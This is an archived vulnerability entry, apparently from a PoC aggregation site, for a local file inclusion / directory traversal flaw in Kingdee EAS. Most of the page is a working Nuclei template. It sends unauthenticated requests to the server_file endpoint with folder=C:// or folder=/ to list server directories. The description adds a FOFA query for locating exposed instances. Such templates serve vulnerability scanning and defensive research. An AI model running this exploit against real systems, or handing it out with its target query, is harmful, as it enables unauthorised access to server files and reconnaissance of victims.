---
title: 'kingdee-eas-directory-traversal: Kingdee EAS - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: 金蝶
product: Kingdee EAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kingdee-eas-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/_-7Ae7Q2BtIdNTsTplKQUH5h92V3jTCKMhVxGq5Zqcb5lmgv2hEwawi9msQO0zqk6xmr2Fe_0X91MQUq0v8w5LneCGz-PcvMsnzlsQH47m4GM1yv7fkh
references:
- https://github.com/H4K6/Goby-POC/blob/main/Kingdee_EAS_server_file_Directory_traversal.go
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/kingdee-eas-directory-traversal.yml
- https://cve.imfht.com/poc_detail/b4d77d0125ab180255fba53676882f5b7b4eb7d6?lang=en
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://vuldb.com/?submit.573678
- https://dev.to/sharon_42e16b8da44dabde6d/kingdee-erp-zero-day-scpsupreghandler-file-upload-exploit-explained-1jen
- https://medium.com/@tvvzvpb186/kingdee-erp-zero-day-scpsupreghandler-file-upload-exploit-explained-f19577066df0
---

# kingdee-eas-directory-traversal: Kingdee EAS - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_-7Ae7Q2BtIdNTsTplKQUH5h92V3jTCKMhVxGq5Zqcb5lmgv2hEwawi9msQO0zqk6xmr2Fe_0X91MQUq0v8w5LneCGz-PcvMsnzlsQH47m4GM1yv7fkh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kingdee EAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kingdee EAS OA server_file is vulnerable to local file inclusion and can allow attackers to obtain sensitive server information.fofa: app="Kingdee-EAS"

## PoC

```yaml
id: kingdee-eas-directory-traversal

info:
  name: Kingdee EAS - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: Kingdee EAS OA server_file is vulnerable to local file inclusion and can allow attackers to obtain sensitive server information.
  reference:
    - https://github.com/nu0l/poc-wiki/blob/main/%E9%87%91%E8%9D%B6OA%20server_file%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: kingdee,lfi,traversal,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/appmonitor/protected/selector/server_file/files?folder=C://&suffix="
      - "{{BaseURL}}/appmonitor/protected/selector/server_file/files?folder=/&suffix="

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"name":"Windows","path":"C:\\\\Windows","folder":true}'
          - '{"name":"root","path":"/root","folder":true}'
        condition: or

      - type: word
        words:
          - "application/json"
        part: header

      - type: status
        status:
          - 200
# digest: 490a00463044022069baf66b979890ceb2caa3c7440f58ee25adeddbcb3e6e5cfeb82b591088dda1022025b20be5c895df245339012017de5a2f1d71a685ccce292fa9472169e8e02a1a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kingdee-eas-directory-traversal-kingdee-eas-local-file-inclusion.yaml`](../../pocs/2025/2025_kingdee-eas-directory-traversal-kingdee-eas-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kingdee-eas-directory-traversal.yaml
- https://github.com/H4K6/Goby-POC/blob/main/Kingdee_EAS_server_file_Directory_traversal.go
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/kingdee-eas-directory-traversal.yml
- https://cve.imfht.com/poc_detail/b4d77d0125ab180255fba53676882f5b7b4eb7d6?lang=en
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://vuldb.com/?submit.573678
- https://dev.to/sharon_42e16b8da44dabde6d/kingdee-erp-zero-day-scpsupreghandler-file-upload-exploit-explained-1jen
- https://medium.com/@tvvzvpb186/kingdee-erp-zero-day-scpsupreghandler-file-upload-exploit-explained-f19577066df0
